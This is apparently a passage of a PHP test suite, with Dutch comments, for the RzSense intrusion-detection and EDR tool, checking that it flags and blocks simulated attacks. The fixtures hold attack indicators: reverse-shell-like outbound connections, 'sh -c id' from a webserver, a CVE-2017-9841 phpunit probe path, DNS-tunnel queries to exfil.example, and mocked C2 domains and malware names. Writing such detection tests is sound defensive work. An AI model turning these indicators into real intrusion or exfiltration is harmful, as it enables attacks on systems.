Edr::process($hd, ['ev' => [['k' => 'f', 't' => time(), 'path' => '/tmp/.cache/kd', 'size' => 1000, 'elf' => 1, 'x' => 1, 'sha' => str_repeat('a', 64)],
    ['k' => 'n', 't' => time() + 1, 'dir' => 'out', 'pid' => 400, 'st' => 5, 'comm' => 'kd', 'exe' => '/tmp/.cache/kd', 'u' => 'root', 'rip' => '198.51.100.99', 'rp' => 3333, 'lp' => 40000]]]);
Chain::check($hd);
$dr = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'chain' AND dkey = 'dropper'", [$hd['id']])->fetch();
ok($dr && (int) $dr['severity'] === 2 && q('SELECT isolate_until > NOW() FROM hosts WHERE id = ?', [$hd['id']])->fetchColumn(), 'keten: binnengehaald en contact naar buiten → server geïsoleerd');
// Verder het netwerk in: login op ci-c vanaf ci-d (waar net een keten was)
Chain::reset();
Chain::lateral($hc, '10.0.0.4', 'bob');
Chain::check($hc);
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'chain' AND dkey = ?", [$hc['id'], 'lateral|' . $hd['id']])->fetchColumn() === 1, 'keten: login vanaf een gehackte eigen server → verder het netwerk in');
// MITRE-overzicht
$ov = Chain::overview(30);
$exe = array_values(array_filter($ov['tactics'], static fn($t) => $t['slug'] === 'initial-access'))[0] ?? [];
$t1190 = array_values(array_filter($exe['techs'] ?? [], static fn($t) => $t['id'] === 'T1190'))[0] ?? [];
ok(($t1190['n'] ?? 0) >= 2 && count($ov['tactics']) >= 14, 'MITRE-overzicht: T1190 gezien (' . ($t1190['n'] ?? 0) . '×)');
ok(count(Chain::signals(30, null, null, 'T1190')) >= 2, 'MITRE: signalen bij een techniek');
// Ongewoon tijdstip: actief op een uur waarop dat nooit gebeurde
for ($d = 1; $d <= 8; $d++) {
    q("INSERT INTO edr_hourly (host_id, hr, kind, n) VALUES (?, ?, 'i', 5) ON DUPLICATE KEY UPDATE n = 5", [$hd['id'], date('Y-m-d', strtotime("-$d day")) . ' ' . sprintf('%02d', (int) date('G') === 10 ? 11 : 10) . ':00:00']);
}
Edr::process($hd, ['ev' => [['k' => 'x', 't' => time(), 'pid' => 500, 'st' => 6, 'uid' => 1000, 'auid' => '1000', 'u' => 'bob', 'exe' => '/usr/bin/ls', 'comm' => 'ls', 'argv' => ['ls'], 'cmd' => 'ls', 'pc' => 'bash']]]);
ok((int) q("SELECT COUNT(*) FROM ids_signals WHERE host_id = ? AND feature = 'hour'", [$hd['id']])->fetchColumn() === 1, 'ongewoon tijdstip: actief op een uur zonder geschiedenis');

section('Dreigingsinformatie (1.112.0)');
// Nep-internet: AbuseIPDB, GreyNoise, Shodan, CIRCL, MalwareBazaar, ThreatFox, Tor, URLhaus
$tiLog = [];
ThreatIntel::$http = static function (string $m, string $url, array $h, ?string $body) use (&$tiLog) {
    $tiLog[] = "$m $url";
    $bad = str_contains($url, '203.0.113.60') || str_contains($url, '203.0.113.61');
    return match (true) {
        str_contains($url, 'abuseipdb.com/api/v2/check') => [200, json_encode(['data' => $bad ? ['abuseConfidenceScore' => 100, 'totalReports' => 523, 'numDistinctUsers' => 210, 'usageType' => 'Data Center/Web Hosting/Transit', 'isp' => 'Evil BV', 'isTor' => false]
            : ['abuseConfidenceScore' => 0, 'totalReports' => 0, 'numDistinctUsers' => 0, 'isWhitelisted' => false]])],
        str_contains($url, 'abuseipdb.com/api/v2/report') => [200, '{"data":{"abuseConfidenceScore":100}}'],
        str_contains($url, 'greynoise') => str_contains($url, '203.0.113.70') ? [200, '{"noise":true,"riot":false,"classification":"benign","name":"Shodan.io"}']
            : ($bad ? [200, '{"noise":true,"riot":false,"classification":"malicious","name":"unknown"}'] : [404, '{"message":"IP not observed"}']),
        str_contains($url, 'internetdb.shodan.io') => [404, '{"detail":"No information available"}'],
        str_contains($url, 'hashlookup.circl.lu') => str_contains($url, str_repeat('b', 64)) ? [200, '{"FileName":"./usr/bin/ls","source":"NSRL"}'] : [404, '{}'],
        str_contains($url, 'mb-api.abuse.ch') => str_contains((string) $body, str_repeat('e', 64)) ? [200, '{"query_status":"ok","data":[{"signature":"XMRig","file_type":"elf","tags":["miner"]}]}'] : [200, '{"query_status":"hash_not_found"}'],
        str_contains($url, 'threatfox') => [200, json_encode(['query_status' => 'ok', 'data' => [['ioc' => '198.51.100.66:443', 'ioc_type' => 'ip:port', 'malware_printable' => 'Cobalt Strike', 'threat_type' => 'botnet_cc'],
            ['ioc' => 'c2.badguys.example', 'ioc_type' => 'domain', 'malware_printable' => 'AsyncRAT', 'threat_type' => 'botnet_cc']]])],
        str_contains($url, 'torbulkexitlist') => [200, "198.51.100.200\n198.51.100.201\n"],
        str_contains($url, 'urlhaus') => [200, "# URLhaus\n127.0.0.1\tmalware.evil.example\n127.0.0.1\tdrop.bad.example\n"],
        default => [0, ''],
    };
};
save_setting('ti_abuseipdb_key', 'test-key');
save_setting('ti_abusech_key', 'test-abusech');
save_setting('ids_mode', 'block');
$v = ThreatIntel::lookupIp('203.0.113.61');
ok($v['verdict'] === 'malicious' && $v['score'] === 100 && str_contains(implode(' ', $v['why']), 'AbuseIPDB 100%'), 'AbuseIPDB 100% + GreyNoise kwaadaardig → bekende aanvaller');
ok(ThreatIntel::lookupIp('203.0.113.70')['verdict'] === 'benign', 'GreyNoise: onschuldige scanner (Shodan) → onschuldig');
ok(ThreatIntel::lookupIp('203.0.113.80')['verdict'] === 'clean', 'niets bekend → niet bekend als aanvaller');
// Wachtrij: login van buiten vanaf een bekende aanvaller → critical, geblokkeerd, oordeel bij het incident
q('DELETE FROM ti_ip');
$li = Ids::raise($hc, 1, 'ssh_login', 'root|203.0.113.60', 'SSH-login van buiten: root vanaf 203.0.113.60', 'Geslaagde login', '203.0.113.60');
$wp = Ids::raise($hc, 1, 'web_payload', 'swag|203.0.113.70', 'Webaanval vanaf 203.0.113.70: scanner', 'scanner', '203.0.113.70');
ok((int) q('SELECT COUNT(*) FROM ti_queue')->fetchColumn() >= 2, 'nieuwe incidenten met een IP van buiten in de wachtrij');
Chain::reset();
ThreatIntel::cron();
$li2 = q('SELECT * FROM ids_incidents WHERE id = ?', [$li])->fetch();
ok((int) $li2['severity'] === 2 && str_contains((string) $li2['detail'], '🌐') && str_contains((string) $li2['detail'], 'bekende aanvaller'), 'login vanaf een bekende aanvaller → critical, met het oordeel');
ok((int) q("SELECT COUNT(*) FROM ids_blocks WHERE host_id = ? AND ip = '203.0.113.60' AND removed_at IS NULL", [$hc['id']])->fetchColumn() === 1, 'bekende aanvaller automatisch geblokkeerd');
ok(q('SELECT status FROM ids_incidents WHERE id = ?', [$wp])->fetchColumn() === 'done', 'webaanval van een onschuldige scanner vanzelf afgehandeld');
ok(ThreatIntel::listed('i', '198.51.100.200')['src'] === 'tor' && (ThreatIntel::domain('x.malware.evil.example')['src'] ?? '') === 'urlhaus'
    && (ThreatIntel::domain('c2.badguys.example')['info'] ?? '') === 'AsyncRAT botnet_cc', 'lijsten opgehaald: Tor, URLhaus en ThreatFox');
// 1.213.1: check.torproject.org weigert (of geeft een foutpagina): dan de reservebron (FireHOL tor_exits)
ok(IpIntel::torIps("<!DOCTYPE html><html>403</html>") === [] && IpIntel::torIps("# tor_exits\n# comment\n198.51.100.210\n198.51.100.211\n") === ['198.51.100.210', '198.51.100.211'],
    'Tor-lijst: foutpagina geweigerd, ipset van FireHOL (met commentaar) gelezen');
$tiOld = ThreatIntel::$http;
ThreatIntel::$http = static function (string $m, string $url, array $h, ?string $body) use ($tiOld) {
    return match (true) {
        str_contains($url, 'torbulkexitlist') => [403, '<html>Forbidden</html>'],
        str_contains($url, 'tor_exits.ipset') => [200, "# FireHOL tor_exits\n198.51.100.220\n"],
        default => $tiOld($m, $url, $h, $body),
    };
};
ThreatIntel::updateLists();
ok(ThreatIntel::listed('i', '198.51.100.220')['src'] === 'tor', 'Tor-lijst niet op te halen bij torproject.org: van de reservebron');
ThreatIntel::$http = $tiOld;
ok(ThreatIntel::domain('example') === null && ThreatIntel::domain('evil.example') === null, 'alleen het domein zelf of een subdomein telt');
// Verbinding met een adres van ThreatFox: meteen critical en proces stoppen
$r = Edr::process($hc, ['ev' => [['k' => 'n', 't' => time(), 'dir' => 'out', 'pid' => 777, 'st' => 70, 'comm' => 'updater', 'exe' => '/opt/x/updater', 'u' => 'root', 'rip' => '198.51.100.66', 'rp' => 443, 'lp' => 50000]]]);
$c2 = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'ti_ip' AND ip = '198.51.100.66'", [$hc['id']])->fetch();
ok($c2 && (int) $c2['severity'] === 2 && str_contains((string) $c2['detail'], 'Cobalt Strike') && ($r['edr_kill'] ?? null) === [[777, 70]], 'verbinding met een botnet-server (ThreatFox) → critical, proces gestopt');
// Bestanden: bekende malware (MalwareBazaar) en een bekend goed bestand (CIRCL)
Edr::process($hc, ['ev' => [['k' => 'f', 't' => time(), 'path' => '/opt/tools/xm', 'size' => 9000, 'elf' => 1, 'x' => 1, 'sha' => str_repeat('e', 64)],
    ['k' => 'f', 't' => time(), 'path' => '/opt/tools/ls', 'size' => 9000, 'elf' => 1, 'x' => 1, 'sha' => str_repeat('b', 64)]]]);
ThreatIntel::cron();
$mw = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'ti_malware'", [$hc['id']])->fetch();
ok($mw && (int) $mw['severity'] === 2 && str_contains((string) $mw['title'], 'XMRig') && str_contains((string) $mw['title'], '/opt/tools/xm'), 'bekende malware (MalwareBazaar) → critical: ' . ($mw['title'] ?? '-'));
ok((ThreatIntel::hash(str_repeat('b', 64))['verdict'] ?? '') === 'known_good', 'bekend goed bestand (CIRCL)');
// Aanval op een lek dat de server echt heeft
q("INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, fixed_version, first_seen) VALUES (?, 'phpunit', '5.6.2', 'composer', 'GHSA-x', 'CVE-2017-9841', '5.6.3', NOW())", [$hc['id']]);
Inspect::requests($hc, [['203.0.113.90', time(), 'POST', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 200, 10, 'curl/8', '-']]);
$wc = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'web_cve'", [$hc['id']])->fetch();
ok($wc && (int) $wc['severity'] === 2 && str_contains((string) $wc['detail'], 'phpunit 5.6.2'), 'aanval op een lek dat deze server heeft (CVE-2017-9841) → critical');
// Melden bij AbuseIPDB (alleen als het aan staat), één keer per dag
$tiLog = [];
ThreatIntel::cron();
ok(!array_filter($tiLog, static fn($l) => str_contains($l, '/report')), 'melden staat standaard uit');
save_setting('ti_report', '1');
ThreatIntel::cron();
ThreatIntel::cron();
ok(count(array_filter($tiLog, static fn($l) => str_contains($l, '/report'))) === count(array_unique(q("SELECT ip FROM ids_blocks WHERE auto = 1 AND created_at >= NOW() - INTERVAL 1 HOUR AND ip NOT LIKE '10.%' AND ip NOT LIKE '192.168.%'")->fetchAll(PDO::FETCH_COLUMN)))
    && q("SELECT reported_at FROM ti_ip WHERE ip = '203.0.113.60'")->fetchColumn(), 'geblokkeerde aanvallers gemeld bij AbuseIPDB, één keer per IP');
save_setting('ti_report', '0');
ThreatIntel::$http = null;

section('Netwerk: YARA, Suricata en DNS via AdGuard (1.113.0)');
Chain::reset();
Edr::process($hc, ['ev' => [['k' => 'f', 't' => time(), 'path' => '/tmp/.x/conf.json', 'size' => 300, 'elf' => 0, 'x' => 1, 'sha' => str_repeat('1', 64), 'yara' => 'rz_cryptominer']]]);
$y = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'edr' AND dkey LIKE 'rz-yara|%'", [$hc['id']])->fetch();
ok($y && (int) $y['severity'] === 2, 'YARA-treffer (cryptominer) → critical');
Edr::process($hc, ['ev' => [['k' => 'f', 't' => time(), 'path' => '/tmp/tool', 'size' => 300, 'elf' => 1, 'x' => 1, 'sha' => str_repeat('2', 64), 'yara' => 'rz_info_upx_packed']]]);
ok((int) q("SELECT severity FROM ids_incidents WHERE host_id = ? AND dkey LIKE 'rz-yara-info|%'", [$hc['id']])->fetchColumn() === 1, 'alleen een aanwijzing (UPX) → warning');
// 1.127.1: de werkmap van dracut (nieuwe initramfs na een kernel-update) is geen 'nieuw programma in /tmp'
$drop = static fn(string $path) => (int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND dkey LIKE 'rz-drop-elf|%' AND detail LIKE ?", [$hc['id'], '%' . $path . '%'])->fetchColumn();
foreach (['/var/tmp/dracut.CbpkW9/initramfs/usr/bin/ps', '/var/tmp/dracutx/ps', '/var/tmp/x/dracut.CbpkW9/ps'] as $k => $p) {
    Edr::process($hc, ['ev' => [['k' => 'f', 't' => time(), 'path' => $p, 'size' => 144536, 'elf' => 1, 'x' => 1, 'sha' => str_repeat((string) (3 + $k), 64)]]]);
}
ok($drop('/var/tmp/dracut.CbpkW9/') === 0, 'programma in de werkmap van dracut (kernel-update) → geen melding');
ok($drop('/var/tmp/dracutx/') === 1 && $drop('/var/tmp/x/dracut.CbpkW9/') === 1, 'alleen de echte vorm dracut.XXXXXX direct in /tmp of /var/tmp wordt overgeslagen');
$r = Edr::process($hc, ['ev' => [], 'info' => ['yara' => 'ok', 'ysha' => '']]);
ok(base64_decode($r['edr_yara'] ?? '') === Edr::yaraRules() && str_contains(Edr::yaraRules(), 'rule rz_php_webshell_eval'), 'YARA-regels naar de agent als hij ze nog niet heeft');
ok(!isset(Edr::process($hc, ['ev' => [], 'info' => ['yara' => 'ok', 'ysha' => hash('sha256', Edr::yaraRules())]])['edr_yara']), 'niet opnieuw als de agent de nieuwste regels heeft');
// Suricata
Suricata::process($hc, [['2026-10-28T10:00:01+0100', '203.0.113.120', 51234, '10.0.0.3', 22, 'TCP', 2001219, 'ET EXPLOIT Something', 'Attempted Administrator Privilege Gain', 1, 'allowed'],
    ['2026-10-28T10:00:02+0100', '10.0.0.3', 40000, '198.51.100.140', 443, 'TCP', 2030000, 'ET MALWARE Cobalt Strike Beacon', 'A Network Trojan was detected', 2, 'allowed'],
    ['2026-10-28T10:00:03+0100', '203.0.113.121', 1, '10.0.0.3', 80, 'TCP', 2100498, 'GPL ATTACK_RESPONSE id check returned root', 'Potentially Bad Traffic', 3, 'allowed']]);
$s1 = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'suricata' AND ip = '203.0.113.120'", [$hc['id']])->fetch();
ok($s1 && (int) $s1['severity'] === 2 && str_contains((string) $s1['detail'], '⛔'), 'Suricata ernst 1 van buiten → critical en geblokkeerd');
$s2 = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'suricata' AND ip = '198.51.100.140'", [$hc['id']])->fetch();
ok($s2 && (int) $s2['severity'] === 1 && (int) q("SELECT COUNT(*) FROM ids_signals WHERE host_id = ? AND feature = 'suricata' AND FIND_IN_SET('command-and-control', tactics)", [$hc['id']])->fetchColumn() >= 1,
    'Suricata C2 van een eigen server naar buiten → warning, signaal Op afstand besturen');
ok(!q("SELECT 1 FROM ids_incidents WHERE type = 'suricata' AND ip = '203.0.113.121'")->fetchColumn(), 'Suricata ernst 3: alleen een signaal');
// DNS via AdGuard
$e = static fn(string $client, string $name, string $reason = 'NotFilteredNotFound', string $status = 'NOERROR', array $answer = []) =>
    ['client' => $client, 'client_info' => ['name' => 'tv-woonkamer'], 'question' => ['name' => $name, 'type' => 'A'], 'reason' => $reason, 'status' => $status, 'answer' => $answer, 'time' => date('c')];
$before = (int) q("SELECT COUNT(*) FROM ids_incidents WHERE type IN ('dns_bad', 'dns_odd')")->fetchColumn();
$list = [$e('192.168.1.77', 'cdn.malware.evil.example'), $e('10.0.0.3', 'c2.badguys.example', 'FilteredBlackList'), $e('192.168.1.78', 'login-bank.example', 'FilteredSafeBrowsing'),
    $e('192.168.1.79', 'ok.example', 'NotFilteredNotFound', 'NOERROR', [['type' => 'A', 'value' => '198.51.100.66']]), $e('192.168.1.80', 'www.nu.nl')];
for ($i = 0; $i < 45; $i++) {
    $list[] = $e('192.168.1.81', bin2hex(random_bytes(16)) . '.exfil.example');
}
for ($i = 0; $i < 35; $i++) {
    $list[] = $e('192.168.1.82', 'xq' . substr(str_shuffle('bcdfghjklmnpqrstvwxz0123456789'), 0, 12) . '.com', 'NotFilteredNotFound', 'NXDOMAIN');
}
DnsWatch::check($list);
$dns = q("SELECT title, severity, dkey FROM ids_incidents WHERE type IN ('dns_bad', 'dns_odd') ORDER BY id")->fetchAll();
$keys = array_column($dns, 'dkey');
ok(in_array('192.168.1.77|cdn.malware.evil.example', $keys, true) && (int) $dns[array_search('192.168.1.77|cdn.malware.evil.example', $keys)]['severity'] === 2, 'malwaredomein (URLhaus, subdomein) → critical');
ok((int) $dns[array_search('10.0.0.3|c2.badguys.example', $keys)]['severity'] === 1 && (int) q("SELECT COUNT(*) FROM ids_signals WHERE host_id = ? AND feature = 'dns_bad'", [$hc['id']])->fetchColumn() === 1,
    'botnetdomein dat AdGuard tegenhield → warning; een eigen server krijgt een signaal');
ok(in_array('192.168.1.78|login-bank.example', $keys, true) && in_array('192.168.1.79|ok.example', $keys, true) && !in_array('192.168.1.80|www.nu.nl', $keys, true),
    'AdGuard Safe Browsing en een antwoord naar een botnet-server gemeld; gewoon domein niet');
ok(in_array('192.168.1.81|tunnel|exfil.example', $keys, true) && in_array('192.168.1.82|dga', $keys, true), 'DNS-tunnel en verzonnen domeinen herkend');
ok(count($dns) - $before === 6, 'precies 6 meldingen');
// De cron: de eerste keer alleen vastleggen, daarna alleen de nieuwe regels
save_setting('adguard_urls', 'http://adguard.test');
$ag = [['data' => [['time' => date('c', time() - 60)] + $e('192.168.1.90', 'old.malware.evil.example')]], ['data' => [['time' => date('c', time() + 5)] + $e('192.168.1.91', 'new.malware.evil.example'),
    ['time' => date('c', time() - 60)] + $e('192.168.1.90', 'old.malware.evil.example')]]];
$call = 0;
DnsWatch::$fetch = static function () use (&$call, $ag) { return [$ag[min($call++, 1)], null]; };
DnsWatch::cron();
DnsWatch::cron();
ok(!q("SELECT 1 FROM ids_incidents WHERE dkey = '192.168.1.90|old.malware.evil.example'")->fetchColumn() && q("SELECT 1 FROM ids_incidents WHERE dkey = '192.168.1.91|new.malware.evil.example'")->fetchColumn(),
    'AdGuard-log: alleen nieuwe regels (de eerste keer alleen vastleggen)');
DnsWatch::$fetch = null;
save_setting('adguard_urls', '');

section('RzSense zelf: toegestaan, nooit ingrijpen (1.114.0)');
ok(in_array("0\tedrself\t" . SM_ROOT, array_map(static fn($l) => implode("\t", array_slice(explode("\t", $l), 0, 3)), Edr::agentLines($hc)), true), 'agent krijgt de map van RzSense (om RzSense zelf te herkennen)');
Chain::reset();
$sig0 = (int) q('SELECT COUNT(*) FROM ids_signals')->fetchColumn();
$inc0 = (int) q('SELECT COUNT(*) FROM ids_incidents')->fetchColumn();
$r = Edr::process($hc, ['ev' => [
    ['k' => 'x', 't' => time(), 'pid' => 8001, 'st' => 5, 'uid' => 33, 'u' => 'www-data', 'exe' => '/usr/bin/dash', 'comm' => 'sh', 'pc' => 'php-fpm8.2', 'cwd' => SM_ROOT . '/public', 'cmd' => 'sh -c timeout 2 getent hosts 203.0.113.5', 'own' => 'rzmon'],
    ['k' => 'x', 't' => time(), 'pid' => 8002, 'uid' => 0, 'u' => 'root', 'exe' => '/usr/bin/ss', 'comm' => 'ss', 'pc' => 'rzmon-agent.sh', 'cmd' => 'ss -tnpH', 'own' => 'agent'],
    ['k' => 'x', 't' => time(), 'pid' => 8003, 'uid' => 0, 'u' => 'root', 'exe' => '/usr/bin/awk', 'comm' => 'awk', 'pc' => 'rzmon-agent.sh', 'cmd' => 'awk {print}', 'own' => 'agent'],
    ['k' => 'n', 't' => time(), 'dir' => 'out', 'pid' => 8004, 'st' => 6, 'comm' => 'bash', 'exe' => '/usr/bin/bash', 'u' => 'root', 'rip' => '203.0.113.200', 'rp' => 4444, 'lp' => 50000, 'own' => 'agent']]]);
ok($r === [] && (int) q('SELECT COUNT(*) FROM ids_incidents')->fetchColumn() === $inc0 && (int) q('SELECT COUNT(*) FROM ids_signals')->fetchColumn() === $sig0,
    'RzSense zelf (ook iets wat op een webshell lijkt): geen incident, niets gestopt, niet voor ketens');
$would = q("SELECT data FROM edr_events WHERE host_id = ? AND own = 'rzmon' AND kind = 'x'", [$hc['id']])->fetchColumn();
ok($would && str_contains((string) json_decode((string) $would, true)['_would'], 'Webserver start een shell'), 'groene regel: zou rz-webshell raken, maar is RzSense zelf');
$sum = json_decode((string) q("SELECT data FROM edr_events WHERE host_id = ? AND kind = 'o' AND own = 'agent' ORDER BY id DESC LIMIT 1", [$hc['id']])->fetchColumn(), true);
ok(($sum['n']['exec'] ?? 0) === 2 && count($sum['s'] ?? []) === 2, 'agent: één samengevatte groene regel per rapport (2 processen)');
ok(q("SELECT 1 FROM edr_events WHERE host_id = ? AND own = 'agent' AND kind = 'n'", [$hc['id']])->fetchColumn() !== false, 'verbinding van de agent die op een reverse shell lijkt: groen, met de regel erbij');
$f = Edr::feed(50, (int) $hc['id']);
$f2 = Edr::feed(50, (int) $hc['id'], false, 0, false);
ok(array_filter($f, static fn($e) => $e['own'] === 'agent' && $e['kind'] === 'own') && !array_filter($f2, static fn($e) => $e['own'] !== null), 'Live: groene regels, en te verbergen');
// Verkeer van of naar RzSense (Suricata, DNS): toegestaan
save_setting('rz_own_ips', json_encode(['10.0.0.9']));
$inc0 = (int) q('SELECT COUNT(*) FROM ids_incidents')->fetchColumn();
Suricata::process($hc, [['2026-10-28T10:00:01+0100', '10.0.0.9', 40000, '10.0.0.3', 22, 'TCP', 2010937, 'ET SCAN Suspicious inbound to SSH (nmap)', 'Attempted Information Leak', 1, 'allowed']]);
DnsWatch::check([['client' => '10.0.0.9', 'client_info' => ['name' => 'rzmon'], 'question' => ['name' => 'x.malware.evil.example'], 'reason' => 'NotFilteredNotFound', 'status' => 'NOERROR', 'time' => date('c')]]);
ok((int) q('SELECT COUNT(*) FROM ids_incidents')->fetchColumn() === $inc0 && (int) q("SELECT COUNT(*) FROM edr_events WHERE own = 'net' AND kind IN ('s', 'd')")->fetchColumn() === 2,
    'netwerkscan van RzSense (Suricata) en DNS van RzSense: geen incident, wel een groene regel');
ok(Ids::protectedIp('10.0.0.9') && Ids::autoBlock($hc, '10.0.0.9', 'test') === null, 'RzSense wordt nooit geblokkeerd');
// 1.263.3: elke actie die een agent aanroept (src/api/agent.php) slaat het doorsturen naar https over (handtekening gaf 302)
preg_match_all('/\\$action === \'((?:agent|ping)[a-z_]*)\'/', (string) file_get_contents(SM_ROOT . '/src/api/agent.php'), $agm);
$agMissing = array_diff(array_unique($agm[1]), (new ReflectionClassConstant('Https', 'AGENT_ACTIONS'))->getValue());
ok(count($agm[1]) > 5 && !$agMissing, 'https-doorsturen: alle agent-acties uitgezonderd' . ($agMissing ? ' (mist: ' . implode(', ', $agMissing) . ')' : ''));
// 1.262.0: een eigen agent-server op internet wordt nooit automatisch geblokkeerd (wel met de hand); oude automatische blokkade telt niet meer
save_setting('ids_mode', 'block');
q("UPDATE hosts SET agent_ip = '198.51.100.77' WHERE id = ?", [$hd['id']]);
q("INSERT INTO ids_blocks (host_id, ip, reason, auto, created_by) VALUES (?, '198.51.100.77', 'automatisch', 1, 'IDS')", [$hc['id']]);
Ids::agentIps(true);
$agb = array_column(Ids::blocksFor((int) $hc['id']), 'ip');
ok(Ids::protectedIp('198.51.100.77') && Ids::autoBlock($hc, '198.51.100.77', 'test') === null && !in_array('198.51.100.77', $agb, true) && !Ids::protectedIp('198.51.100.78'),
    'eigen agent-server (publiek IP): nooit automatisch geblokkeerd, oude automatische blokkade vervalt');
q("INSERT INTO ids_blocks (host_id, ip, reason, auto, created_by) VALUES (?, '198.51.100.77', 'met de hand', 0, 'admin')", [$hc['id']]);
ok(in_array('198.51.100.77', array_column(Ids::blocksFor((int) $hc['id']), 'ip'), true), 'met de hand blokkeren kan nog wel');
q("DELETE FROM ids_blocks WHERE ip = '198.51.100.77'");
q('UPDATE hosts SET agent_ip = NULL WHERE id = ?', [$hd['id']]);
Ids::agentIps(true);

section('Bescherming: waarom, trigger en actie (1.115.0)');
save_setting('ids_mode', 'block');
Protect::reset();
$b = Ids::autoBlock($hd, '203.0.113.150', 'Brute force: 12 mislukte SSH-logins in 10 min');
$bf = Ids::raise($hd, 1, 'bruteforce', '203.0.113.150', 'Brute force op SSH vanaf 203.0.113.150 (12 pogingen in 10 min)', 'Gebruikers: root, admin · ⛔ ' . $b, '203.0.113.150');
$x = Protect::describe(q('SELECT * FROM ids_incidents WHERE id = ?', [$bf])->fetch());
ok(($x['card']['id'] ?? '') === 'bruteforce' && str_contains($x['why'], 'Meer dan 10 mislukte SSH-logins binnen 10 minuten'), 'waarom: de regel met de drempel');
ok($x['trigger'] === 'Gebruikers: root, admin', 'trigger: de feiten, zonder de actie (' . $x['trigger'] . ')');
ok(($x['actions'][0]['t'] ?? '') === 'block' && $x['actions'][0]['ok'] === true && str_contains($x['actions'][0]['text'], 'IP geblokkeerd tot'), 'actie: IP geblokkeerd, met de tijd');
Ids::unblock((int) q("SELECT id FROM ids_blocks WHERE ip = '203.0.113.150' AND removed_at IS NULL")->fetchColumn(), 'Rehman');
$x = Protect::describe(q('SELECT * FROM ids_incidents WHERE id = ?', [$bf])->fetch());
ok(str_contains($x['actions'][0]['text'], 'gedeblokkeerd door Rehman'), 'stand bijgewerkt: gedeblokkeerd door wie');
$r = Edr::process($hd, ['ev' => [['k' => 'x', 't' => time(), 'pid' => 9100, 'st' => 44, 'uid' => 33, 'u' => 'www-data', 'exe' => '/usr/bin/dash', 'comm' => 'sh', 'argv' => ['sh', '-c', 'id'], 'cmd' => 'sh -c id', 'pc' => 'php-fpm8.2']]]);
$ws = q("SELECT * FROM ids_incidents WHERE host_id = ? AND type = 'edr' AND dkey LIKE 'rz-webshell|%' ORDER BY id DESC LIMIT 1", [$hd['id']])->fetch();
$x = Protect::describe($ws);
ok(($x['card']['id'] ?? '') === 'webshell' && str_contains($x['actions'][0]['text'], 'proces 9100 wordt gestopt') && str_contains($x['why'], 'webserver'), 'webshell: waarom uit de regel, proces wordt gestopt');
q("UPDATE ids_kills SET done_at = NOW(), result = ? WHERE pid = 9100", [t('gestopt')]);
ok(Protect::describe($ws)['actions'][0]['ok'] === true, 'stand bijgewerkt: gestopt, bevestigd door de agent');
save_setting('ids_mode', 'learn');
$wl = Ids::raise($hd, 1, 'web_payload', 'swag|203.0.113.151', 'Webaanval vanaf 203.0.113.151: SQL-injectie', '1 verdachte verzoek(en)', '203.0.113.151');
$x = Protect::describe(q('SELECT * FROM ids_incidents WHERE id = ?', [$wl])->fetch());
ok(($x['actions'][0]['t'] ?? '') === 'learn' && str_contains($x['actions'][0]['text'], 'IP blokkeren'), 'modus Leren: wat RzSense in Blokkeren zou doen');
$p = Protect::pushText($bf);
ok(str_contains($p, 'Waarom: Meer dan 10') && str_contains($p, 'Trigger: Gebruikers') && str_contains($p, 'Actie: ↩'), 'Pushover: waarom, trigger en actie');
$all = Protect::describeAll(q('SELECT * FROM ids_incidents WHERE id IN (?, ?)', [$bf, $wl])->fetchAll());
ok(($all[$bf]['card'] ?? '') === 'bruteforce' && ($all[$wl]['acts'][0][2] ?? '') === 'learn', 'lijst: kaart en acties per incident');
$ov = Protect::overview();
$bfc = array_values(array_filter($ov['cards'], static fn($c) => $c['id'] === 'bruteforce'))[0] ?? [];
ok($ov['total'] >= 25 && ($bfc['n'] ?? 0) >= 1 && count(array_filter($ov['cards'], static fn($c) => $c['toggle'] !== null)) >= 18, 'Bescherming: kaarten met schakelaar en cijfers (' . $ov['total'] . ')');
// Een oud incident (zonder modus, met de actie alleen in de tekst) krijgt toch een uitleg
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, 2, 'revshell', 'x', 'Reverse shell', 'bash -i · ⛔ server geïsoleerd (24 uur)', NULL)", [$hd['id']]);
$x = Protect::describe(q('SELECT * FROM ids_incidents ORDER BY id DESC LIMIT 1')->fetch());
ok(($x['card']['id'] ?? '') === 'revshell' && in_array('isolate', array_column($x['actions'], 't'), true), 'oud incident: kaart en isolatie uit de tekst');
save_setting('ids_mode', 'learn');

section('Moderne IDS-pagina (1.117.0)');
ok(setting('ids_modern') === '1', 'moderne weergave staat standaard aan');
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, 1, 'web_attack', 'swag|203.0.113.9', 'SWAG: aanvalspad /.env vanaf 203.0.113.9', '', '203.0.113.9')", [$hd['id']]);
$swagId = (int) db()->lastInsertId();
save_setting('ids_modern', '0');
Installer::runSchema();
ok(setting('ids_modern') === '0', 'een update zet de keuze voor de compacte weergave niet terug');
ok(q('SELECT title FROM ids_incidents WHERE id = ?', [$swagId])->fetchColumn() === 'Web: aanvalspad /.env vanaf 203.0.113.9'
    && Ids::reasonText('SWAG: scanner sqlmap') === 'Web: scanner sqlmap', 'webaanval: "SWAG:" heet na een update "Web:" (incidenten en blokkades)');
save_setting('ids_modern', '1');
// 1.394.3: valse incidenten over RzSense zelf gaan bij een update weg, met hun wachtende "proces stoppen"; echte blijven
q("INSERT INTO ids_incidents (host_id, severity, type, dkey, title, detail, ip) VALUES (?, 2, 'edr', 'c0d3734d-330f-4a03-aae2-65dacc6a8222|/usr/bin/sed<bash', 'Sigma: Webshell Remote Command Execution · sed', 'Trigger: sed -n s/x/y/p /tmp/rzsense-le.conf · ⛔ proces 4242 wordt gestopt', NULL),
    (?, 1, 'edr', 'rz-hidden-exec|/usr/local/bin/.rzsense-new<rzsense', 'Verborgen programma gestart · .rzsense-new', 'Trigger: /usr/local/bin/.rzsense-new version', NULL),
